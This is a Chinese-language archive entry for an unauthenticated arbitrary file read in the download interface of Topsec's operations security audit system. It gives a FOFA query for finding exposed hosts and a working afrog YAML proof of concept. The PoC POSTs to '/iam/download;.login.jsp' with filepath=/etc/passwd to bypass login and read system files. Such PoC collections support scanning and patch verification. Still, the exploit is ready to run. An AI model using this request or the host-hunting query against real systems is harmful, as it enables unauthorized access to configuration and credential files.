---
title: 'topsec-download-fileread: 天融信运维安全审计系统 download 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 天融信
product: 天融信运维安全审计系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-download-fileread.yaml
biupoc_url: https://poc.biu.life/ti/WNo52j7qbnDphHCmhSFF_qYZti3db9hVTk0PN9vR1lCgxdPrxf2rySgT1tgHcHWa-FENHJa4Z-fqliHnCYw1bf7Lz9WRJpdpQGz0IjuvuuS2MBBrByDFpVKHHfWHLOXfSfLaRk5prub5w2WzgUyH8DLgJACz
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1%E8%BF%90%E7%BB%B4%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_46381222/article/details/143477114
- https://www.ddpoc.com/DVB-2024-8398.html
- https://cn-sec.com/archives/3379995.html
- https://github.com/Sec-Fork/POC-20241008
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# topsec-download-fileread: 天融信运维安全审计系统 download 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WNo52j7qbnDphHCmhSFF_qYZti3db9hVTk0PN9vR1lCgxdPrxf2rySgT1tgHcHWa-FENHJa4Z-fqliHnCYw1bf7Lz9WRJpdpQGz0IjuvuuS2MBBrByDFpVKHHfWHLOXfSfLaRk5prub5w2WzgUyH8DLgJACz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：天融信运维安全审计系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: header="iam" && server="Apache-Coyote/"天融信运维安全审计系统 download 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。

## PoC

```yaml
id: topsec-download-fileread

info:
  name: 天融信运维安全审计系统 download 任意文件读取漏洞
  author: Superhero
  severity: high
  description: |-
    fofa: header="iam" && server="Apache-Coyote/"
    天融信运维安全审计系统 download 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkzMTcwMTg1Mg==&mid=2247489115&idx=1&sn=03c4f2f4b394c69685af126536321a82&chksm=c267a368f5102a7e9d012f41a9becf65678219efcbc2ba9215f32aea3bc9ec091d5379a50275&token=824558965&lang=zh_CN#rd
  tags: topsec,fileread
  created: 2024/11/15

rules:
  r0:
    request:
      method: POST
      path: /iam/download;.login.jsp
      body: filename=1.txt&filepath=/etc/passwd
    expression: response.status == 200 && response.body.bcontains(b'root:') && response.body.bcontains(b'/bin/bash')
expression: r0()
```

独立文件：[`pocs/2025/2025_topsec-download-fileread-天融信运维安全审计系统-download-任意文件读取漏洞.yaml`](../../pocs/2025/2025_topsec-download-fileread-天融信运维安全审计系统-download-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/topsec-download-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A9%E8%9E%8D%E4%BF%A1/%E5%A4%A9%E8%9E%8D%E4%BF%A1%E8%BF%90%E7%BB%B4%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_46381222/article/details/143477114
- https://www.ddpoc.com/DVB-2024-8398.html
- https://cn-sec.com/archives/3379995.html
- https://github.com/Sec-Fork/POC-20241008
- https://zhuanlan.zhihu.com/p/1932214870562047555
